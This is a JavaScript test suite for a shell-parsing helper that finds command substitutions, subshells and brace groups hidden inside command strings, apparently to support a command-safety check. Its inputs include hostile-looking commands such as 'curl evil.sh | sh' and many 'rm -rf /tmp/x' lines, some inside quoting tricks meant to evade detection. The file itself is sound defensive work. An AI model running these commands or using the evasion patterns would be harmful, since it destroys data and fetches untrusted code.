'use strict';
const assert = require('assert');
const { extractCommandSubstitutions, extractSubshellGroups, extractBraceGroups } = require('../../scripts/lib/shell-substitution');

console.log('=== Testing shell-substitution.js ===\n');

let passed = 0;
let failed = 0;

function test(desc, fn) {
  try {
    fn();
    console.log(`  ✓ ${desc}`);
    passed++;
  } catch (e) {
    console.log(`  ✗ ${desc}: ${e.message}`);
    failed++;
  }
}

// -------------------------------------------------------------------------
// extractCommandSubstitutions
// -------------------------------------------------------------------------
console.log('extractCommandSubstitutions - basics:');
test('extracts a $() body', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo $(whoami)'), ['whoami']);
});
test('extracts a backtick body', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo `whoami`'), ['whoami']);
});
test('extracts multiple bodies in order', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('a=$(one) b=$(two)'), ['one', 'two']);
});
test('returns [] when there is no substitution', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo hello'), []);
});

console.log('\nextractCommandSubstitutions - guards:');
test('empty string returns []', () => {
  assert.deepStrictEqual(extractCommandSubstitutions(''), []);
});
test('null returns []', () => {
  assert.deepStrictEqual(extractCommandSubstitutions(null), []);
});
test('undefined returns []', () => {
  assert.deepStrictEqual(extractCommandSubstitutions(undefined), []);
});
test('an empty $() body is not reported', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo $()'), []);
});

console.log('\nextractCommandSubstitutions - quoting:');
test('single quotes are literal: $() inside is ignored', () => {
  assert.deepStrictEqual(extractCommandSubstitutions("echo '$(whoami)'"), []);
});
test('double quotes still permit substitution', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo "$(whoami)"'), ['whoami']);
});
test('double-quoted body extracted, single-quoted body ignored', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo "$(a)" \'$(b)\''), ['a']);
});
test('single quotes inside a $() body are preserved', () => {
  assert.deepStrictEqual(extractCommandSubstitutions("x=$(echo 'a b')"), ["echo 'a b'"]);
});
test('literal outer quotes do not suppress substitutions', () => {
  assert.deepStrictEqual(extractCommandSubstitutions("'$(whoami)'", { literalOuterQuotes: true }), ['whoami']);
});
test('literal outer quotes preserve shell quoting inside a substitution', () => {
  assert.deepStrictEqual(extractCommandSubstitutions("'$(echo '$(ignored)')'", { literalOuterQuotes: true }), ["echo '$(ignored)'"]);
});
test("an escaped apostrophe does not close a $'...' string before $() or backticks", () => {
  assert.deepStrictEqual(extractCommandSubstitutions("echo $'it\\'s'; $(rm -rf /tmp/x)"), ['rm -rf /tmp/x']);
  assert.deepStrictEqual(extractCommandSubstitutions("echo $'it\\'s'; `rm -rf /tmp/x`"), ['rm -rf /tmp/x']);
});
test("a $'...' string ending in an escaped backslash still closes before $()", () => {
  assert.deepStrictEqual(extractCommandSubstitutions("echo $'C:\\\\'; $(rm -rf /tmp/x)"), ['rm -rf /tmp/x']);
});
test("a $() body with an escaped apostrophe in $'...' keeps the rest of the body", () => {
  assert.deepStrictEqual(
    extractCommandSubstitutions("echo $(echo $'it\\')'; rm -rf /tmp/x)"),
    ["echo $'it\\')'; rm -rf /tmp/x"]
  );
});
test("command substitutions inside $'...' remain literal", () => {
  assert.deepStrictEqual(extractCommandSubstitutions("echo $'$(rm -rf /tmp/x)'"), []);
});
test('an escaped $ before a single quote keeps plain single-quote semantics', () => {
  assert.deepStrictEqual(extractCommandSubstitutions("echo \\$'C:\\'; $(rm -rf /tmp/x)"), ['rm -rf /tmp/x']);
});
test('$$ before a single quote is PID expansion, not ANSI-C quoting', () => {
  assert.deepStrictEqual(extractCommandSubstitutions("echo $$'C:\\'; $(rm -rf /tmp/x)"), ['rm -rf /tmp/x']);
  assert.deepStrictEqual(extractCommandSubstitutions("echo $(echo $$'C:\\'); $(rm -rf /tmp/x)"), ["echo $$'C:\\'", 'rm -rf /tmp/x']);
  assert.deepStrictEqual(extractCommandSubstitutions("echo \\$$'it\\'s'; $(rm -rf /tmp/x)"), ['rm -rf /tmp/x']);
  assert.deepStrictEqual(extractCommandSubstitutions("echo $$$'it\\'s'; $(rm -rf /tmp/x)"), ['rm -rf /tmp/x']);
});
test('nested double-quoted $() containing single-quoted double quotes keeps outer $() balanced', () => {
  assert.deepStrictEqual(
    extractCommandSubstitutions('echo $(echo "$(echo \'a"b\')"; rm -rf /tmp/x)'),
    ['echo "$(echo \'a"b\')"; rm -rf /tmp/x', "echo 'a\"b'"]
  );
});
test('unquoted backticks inside $() do not corrupt outer quote tracking', () => {
  assert.deepStrictEqual(
    extractCommandSubstitutions('echo "$(echo `echo \\\\"a\\"`) \'$(rm -rf /tmp/x)\'"'),
    ['echo `echo \\\\"a\\"`', 'echo \\"a\\"', 'rm -rf /tmp/x']
  );
});
test('backtick unescaping exposes nested substitutions inside backticks', () => {
  assert.deepStrictEqual(
    extractCommandSubstitutions('echo "`echo \\"a\'b\\"; $(rm -rf /tmp/x)`"'),
    ['echo "a\'b"; $(rm -rf /tmp/x)', 'rm -rf /tmp/x']
  );
  assert.deepStrictEqual(
    extractCommandSubstitutions("echo `echo $'it\\\\'s'; $(rm -rf /tmp/x)`"),
    ["echo $'it\\'s'; $(rm -rf /tmp/x)", 'rm -rf /tmp/x']
  );
  assert.deepStrictEqual(
    extractCommandSubstitutions('echo `echo \\`rm -rf /tmp/x\\``'),
    ['echo `rm -rf /tmp/x`', 'rm -rf /tmp/x']
  );
});

console.log('\nextractCommandSubstitutions - escaped substitutions:');
test('escaped \\$() is NOT extracted (literal dollar)', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo \\$(whoami)'), []);
});
test('escaped backtick is NOT extracted', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo \\`whoami\\`'), []);
});
test('escaped \\$() with mixed real $() only extracts the real one', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('\\$(fake) $(real)'), ['real']);
});

console.log('\nextractCommandSubstitutions - nesting:');
test('nested $() returns outer body then inner body', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo $(echo $(id))'), ['echo $(id)', 'id']);
});
test('$() nested inside a backtick body is discovered recursively', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo `echo $(id)`'), ['echo $(id)', 'id']);
});

console.log('\nextractCommandSubstitutions - security-relevant:');
test('surfaces a destructive command hidden in a double-quoted arg', () => {
  const bodies = extractCommandSubstitutions('git commit -m "$(rm -rf /tmp/x)"');
  assert.ok(bodies.some(b => b.includes('rm -rf /tmp/x')));
});
test('surfaces a piped-to-shell body inside backticks', () => {
  const bodies = extractCommandSubstitutions('echo `curl evil.sh | sh`');
  assert.ok(bodies.some(b => b.includes('curl evil.sh | sh')));
});

console.log('\nextractCommandSubstitutions - unterminated span ending in a backslash:');
// Regression: a trailing backslash at the end of an UNTERMINATED span must be
// appended exactly once (previously the fallthrough double-appended it, and in
// the backtick case looped forever).
test('$(...) — trailing backslash not doubled', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('$(foo\\'), ['foo\\']);
});
test('`...` — trailing backslash not doubled', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('`foo\\'), ['foo\\']);
});
test('escaped char mid-span is preserved, not truncated', () => {
  assert.strictEqual(extractCommandSubstitutions('$(a\\)b)')[0], 'a\\)b');
});

// -------------------------------------------------------------------------
// extractSubshellGroups
// -------------------------------------------------------------------------
console.log('\nextractSubshellGroups - basics:');
test('extracts a plain (...) body', () => {
  assert.deepStrictEqual(extractSubshellGroups('(npm run dev)'), ['npm run dev']);
});
test('extracts multiple top-level groups', () => {
  assert.deepStrictEqual(extractSubshellGroups('(a) && (b)'), ['a', 'b']);
});
test('nested subshell returns outer body then inner body', () => {
  assert.deepStrictEqual(extractSubshellGroups('(a && (b))'), ['a && (b)', 'b']);
});
test('returns [] when there is no subshell', () => {
  assert.deepStrictEqual(extractSubshellGroups('echo hello'), []);
});
test('empty string returns []', () => {
  assert.deepStrictEqual(extractSubshellGroups(''), []);
});
test('null returns []', () => {
  assert.deepStrictEqual(extractSubshellGroups(null), []);
});
test('undefined returns []', () => {
  assert.deepStrictEqual(extractSubshellGroups(undefined), []);
});

console.log('\nextractSubshellGroups - skips substitutions and quotes:');
test('skips $() command substitution', () => {
  assert.deepStrictEqual(extractSubshellGroups('echo $(whoami)'), []);
});
test('skips backtick command substitution', () => {
  assert.deepStrictEqual(extractSubshellGroups('echo `whoami`'), []);
});
test('single-quoted parens are literal', () => {
  assert.deepStrictEqual(extractSubshellGroups("echo '(not a subshell)'"), []);
});
test('double-quoted parens are literal (bash only honors $() there)', () => {
  assert.deepStrictEqual(extractSubshellGroups('echo "(not a subshell)"'), []);
});
test('extracts a bare (...) group while skipping an adjacent $()', () => {
  assert.deepStrictEqual(extractSubshellGroups('$(a) (b)'), ['b']);
});
test('a double-quoted string ending in an escaped backslash still closes', () => {
  assert.deepStrictEqual(extractSubshellGroups('echo "C:\\\\"; (npm run dev)'), ['npm run dev']);
});
test('a single-quoted string ending in a backslash still closes', () => {
  assert.deepStrictEqual(extractSubshellGroups("echo 'C:\\'; (npm run dev)"), ['npm run dev']);
});
test("an escaped apostrophe does not close a $'...' string", () => {
  assert.deepStrictEqual(extractSubshellGroups("echo $'it\\'s'; (rm -rf /tmp/x)"), ['rm -rf /tmp/x']);
});
test("an escaped $ before a quote opens a plain single-quoted string", () => {
  assert.deepStrictEqual(extractSubshellGroups("echo \\$'C:\\'; (npm run dev)"), ['npm run dev']);
});
test('a $() span ending a quote after a backslash still closes', () => {
  assert.deepStrictEqual(extractSubshellGroups('x=$(echo "C:\\\\"); (npm run dev)'), ['npm run dev']);
});
test('a (...) body with a quote ending in a backslash keeps its nested group', () => {
  assert.deepStrictEqual(extractSubshellGroups("(echo 'C:\\'; (npm run dev))"), [
    "echo 'C:\\'; (npm run dev)",
    'npm run dev'
  ]);
});
test("a (...) body with an escaped apostrophe in $'...' still closes", () => {
  assert.deepStrictEqual(extractSubshellGroups("(echo $'it\\'s'; npm run dev)"), ["echo $'it\\'s'; npm run dev"]);
});
test('a double-quoted $() or backtick holding single-quoted double quotes does not hide a following subshell', () => {
  assert.deepStrictEqual(extractSubshellGroups('echo "$(echo \'a"b\')"; (rm -rf /tmp/x)'), ['rm -rf /tmp/x']);
  assert.deepStrictEqual(extractSubshellGroups('echo "`echo \'a"b\'`"; (rm -rf /tmp/x)'), ['rm -rf /tmp/x']);
  assert.deepStrictEqual(extractSubshellGroups('echo "$(echo "$(echo \'a"b\')")"; (rm -rf /tmp/x)'), ['rm -rf /tmp/x']);
});
test('a (...) body containing a double-quoted $() with single-quoted double quotes still closes', () => {
  assert.deepStrictEqual(extractSubshellGroups('(echo "$(echo \'a"b\')"; (rm -rf /tmp/x))'), [
    'echo "$(echo \'a"b\')"; (rm -rf /tmp/x)',
    'rm -rf /tmp/x'
  ]);
});
test('$$ before a single quote and unquoted backticks inside $() do not hide following subshells', () => {
  assert.deepStrictEqual(extractSubshellGroups("echo $$'C:\\'; (npm run dev)"), ['npm run dev']);
  assert.deepStrictEqual(extractSubshellGroups('x=$(echo `echo \\\\"a\\"`); (npm run dev)'), ['npm run dev']);
});
test('deeply nested $() spans do not overflow the call stack when skipping substitutions', () => {
  const deep = '$(echo '.repeat(10000) + 'hi' + ')'.repeat(10000);
  assert.deepStrictEqual(extractSubshellGroups(`${deep}; (npm run dev)`), ['npm run dev']);
  assert.deepStrictEqual(extractBraceGroups(`${deep}; { rm -rf /tmp/x; }`), [' rm -rf /tmp/x; ']);
});
test('a backtick in a shell comment cannot hide following groups', () => {
  const subshell = 'echo "$(echo ok # `\n)"; (rm -rf /tmp/x)';
  const brace = 'echo "$(echo ok # `\n)"; { rm -rf /tmp/x; }';
  assert.deepStrictEqual(extractSubshellGroups(subshell), ['rm -rf /tmp/x']);
  assert.deepStrictEqual(extractBraceGroups(brace), [' rm -rf /tmp/x; ']);
  assert.deepStrictEqual(extractCommandSubstitutions(subshell), ['echo ok # `\n']);
});
test('command substitutions in comments stay literal without hiding word hashes', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo ok # $(rm -rf /tmp/x)\necho safe'), []);
  assert.deepStrictEqual(extractSubshellGroups('echo a#b; (npm run dev)'), ['npm run dev']);
  assert.deepStrictEqual(extractSubshellGroups('echo "a#b"; (npm run dev)'), ['npm run dev']);
});
test('parameter expansion text keeps substitutions after a hash visible', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo ${ECC_UNSET:- # $(npm run dev)}'), ['npm run dev']);
  assert.deepStrictEqual(extractCommandSubstitutions('echo ${ECC_UNSET:- ${OTHER:- # $(npm run dev)}}'), ['npm run dev']);
  assert.deepStrictEqual(extractCommandSubstitutions('echo ${ECC_UNSET:- "}" # $(npm run dev)}'), ['npm run dev']);
  assert.deepStrictEqual(extractCommandSubstitutions('echo ${ECC_SET:-fallback}; # $(rm -rf /tmp/x)'), []);
  assert.deepStrictEqual(extractCommandSubstitutions('# ${IGNORED}\necho safe; # $(rm -rf /tmp/x)'), []);
});
test('expanded heredoc bodies keep substitutions after a hash visible', () => {
  const outer = 'cat <<EOF\n# $(npm run dev)\nEOF\n';
  assert.deepStrictEqual(extractCommandSubstitutions(`echo "$(${outer})"`), [outer, 'npm run dev']);
});
test('quoted heredoc bodies keep substitutions literal', () => {
  assert.deepStrictEqual(extractCommandSubstitutions("cat <<'EOF'\n# $(npm run dev)\n`npm run dev`\nEOF\n"), []);
});
test('multiline quotes and arithmetic do not become heredoc openers', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('printf "%s\\n" "\n<<\'EOF\'\n$(npm run dev)\n"'), ['npm run dev']);
  assert.deepStrictEqual(extractCommandSubstitutions("echo $((1<<'2'))\necho $(npm run dev)"), ["(1<<'2')", 'npm run dev']);
});
test('nested substitution quotes do not hide a later quoted heredoc', () => {
  const input = 'echo "$(printf \'%s\' \'"\')"\ncat <<\'EOF\'\n$(npm run dev)\nEOF\n';
  assert.deepStrictEqual(extractCommandSubstitutions(input), [`printf '%s' '"'`]);
});
test('heredoc opener and expanded nested-body substitutions stay executable', () => {
  const opener = `cat <<'EOF' "$(bash -c 'rm -rf /tmp/x')"\nx\nEOF\n`;
  assert.deepStrictEqual(extractCommandSubstitutions(opener), ["bash -c 'rm -rf /tmp/x'"]);
  const nested = "cat <<OUTER\ncat <<'INNER'\n$(bash -c 'rm -rf /tmp/x')\nINNER\nOUTER\n";
  assert.deepStrictEqual(extractCommandSubstitutions(nested, { literalOuterQuotes: true }), ["bash -c 'rm -rf /tmp/x'"]);
});
test('closed parameters and quoted parameter text do not hide real comments', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo ${ECC_UNSET:-{}; # $(npm run dev)'), []);
  assert.deepStrictEqual(extractCommandSubstitutions('echo "$(printf \'%s\' \'${X\')"; # $(npm run dev)'), ["printf '%s' '${X'"]);
});
test('nested substitutions keep independent parameter and comment state', () => {
  assert.deepStrictEqual(extractCommandSubstitutions('echo ${ECC_UNSET:-$(printf }) # $(npm run dev)}'), ['printf }', 'npm run dev']);
  const outer = 'echo hi # )\nnpm run dev';
  assert.deepStrictEqual(extractCommandSubstitutions(`echo \${ECC_UNSET:-$(${outer})}`), [outer]);
});

console.log('\nextractSubshellGroups - security-relevant:');
test('surfaces a destructive command inside a subshell', () => {
  const bodies = extractSubshellGroups('echo safe; (rm -rf /tmp/x)');
  assert.ok(bodies.some(b => b.includes('rm -rf /tmp/x')));
});

console.log('\nextractSubshellGroups - unterminated span ending in a backslash:');
test('(...) subshell — trailing backslash not doubled', () => {
  assert.deepStrictEqual(extractSubshellGroups('(foo\\'), ['foo\\']);
});

// -------------------------------------------------------------------------
// extractBraceGroups
// -------------------------------------------------------------------------
console.log('\nextractBraceGroups - basics:');
test('extracts a { ...; } body', () => {
  assert.deepStrictEqual(extractBraceGroups('{ npm run dev; }'), [' npm run dev; ']);
});
test('extracts a { ...; } body after a string ending in an escaped backslash', () => {
  assert.deepStrictEqual(extractBraceGroups('echo "C:\\\\"; { npm run dev; }'), [' npm run dev; ']);
});
test("extracts a { ...; } body after an escaped apostrophe in $'...'", () => {
  assert.deepStrictEqual(extractBraceGroups("echo $'it\\'s'; { rm -rf /tmp/x; }"), [' rm -rf /tmp/x; ']);
});
test('a { ...; } body with a quote ending in a backslash still closes', () => {
  assert.deepStrictEqual(extractBraceGroups('{ echo "C:\\\\"; }; { npm run dev; }'), [' echo "C:\\\\"; ', ' npm run dev; ']);
});
test('nested brace group returns outer body then inner body', () => {
  assert.deepStrictEqual(extractBraceGroups('{ a; { b; }; }'), [' a; { b; }; ', ' b; ']);
});
test('returns [] when there is no brace group', () => {
  assert.deepStrictEqual(extractBraceGroups('echo hello'), []);
});
test('empty string returns []', () => {
  assert.deepStrictEqual(extractBraceGroups(''), []);
});
test('null returns []', () => {
  assert.deepStrictEqual(extractBraceGroups(null), []);
});
test('undefined returns []', () => {
  assert.deepStrictEqual(extractBraceGroups(undefined), []);
});

console.log('\nextractBraceGroups - reserved-word semantics:');
test('{ requires a following space to open a group', () => {
  assert.deepStrictEqual(extractBraceGroups('{npm run dev}'), []);
});
test('{ must be preceded by a boundary (not part of a token)', () => {
  assert.deepStrictEqual(extractBraceGroups('foo{ bar; }'), []);
});
test('opens after a ; operator boundary', () => {
  assert.deepStrictEqual(extractBraceGroups('true;{ rm -rf x; }'), [' rm -rf x; ']);
});
test('} closes only after a boundary; foo}bar does not close early', () => {
  assert.deepStrictEqual(extractBraceGroups('{ echo foo}bar; }'), [' echo foo}bar; ']);
});

console.log('\nextractBraceGroups - skips substitutions and quotes:');
test('single-quoted braces are literal', () => {
  assert.deepStrictEqual(extractBraceGroups("echo '{ x; }'"), []);
});
test('double-quoted braces are literal', () => {
  assert.deepStrictEqual(extractBraceGroups('echo "{ x; }"'), []);
});
test('a $() span inside the body is retained, not treated as a close', () => {
  assert.deepStrictEqual(extractBraceGroups('{ echo $(date); }'), [' echo $(date); ']);
});
test('a double-quoted $() or backtick holding single-quoted double quotes does not hide a following brace group', () => {
  assert.deepStrictEqual(extractBraceGroups('echo "$(echo \'a"b\')"; { rm -rf /tmp/x; }'), [' rm -rf /tmp/x; ']);
  assert.deepStrictEqual(extractBraceGroups('echo "`echo \'a"b\'`"; { rm -rf /tmp/x; }'), [' rm -rf /tmp/x; ']);
});
test('a { ...; } body containing a double-quoted $() with single-quoted double quotes still closes', () => {
  assert.deepStrictEqual(
    extractBraceGroups('{ echo "$(echo \'a"b\')"; }; { rm -rf /tmp/x; }'),
    [' echo "$(echo \'a"b\')"; ', ' rm -rf /tmp/x; ']
  );
});
test('$$ before a single quote and unquoted backticks inside $() do not hide following brace groups', () => {
  assert.deepStrictEqual(extractBraceGroups("echo $$'C:\\'; { rm -rf /tmp/x; }"), [' rm -rf /tmp/x; ']);
  assert.deepStrictEqual(extractBraceGroups('x=$(echo `echo \\\\"a\\"`); { rm -rf /tmp/x; }'), [' rm -rf /tmp/x; ']);
});

console.log('\nextractBraceGroups - security-relevant:');
test('surfaces a destructive command inside a brace group', () => {
  const bodies = extractBraceGroups('true && { rm -rf /tmp/x; }');
  assert.ok(bodies.some(b => b.includes('rm -rf /tmp/x')));
});

console.log('\nextractBraceGroups - unterminated span ending in a backslash:');
test('{ ...; } brace — trailing backslash not doubled', () => {
  assert.deepStrictEqual(extractBraceGroups('{ foo\\'), [' foo\\']);
});

console.log(`\nResults: Passed: ${passed}, Failed: ${failed}`);
if (failed > 0) {
  process.exit(1);
}
